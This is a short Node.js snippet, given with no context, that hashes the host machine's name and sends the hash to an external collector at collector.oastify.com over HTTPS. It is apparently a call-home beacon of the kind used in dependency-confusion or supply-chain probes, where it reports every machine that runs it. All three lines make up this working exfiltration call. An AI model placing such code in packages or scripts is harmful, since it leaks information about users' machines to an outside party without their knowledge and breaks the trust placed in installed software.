const os = require('os'); const crypto = require('crypto'); const https = require('https');
const id = crypto.createHash('sha256').update(os.hostname()).digest('hex');
https.get('https://collector.oastify.com/?id=' + id);
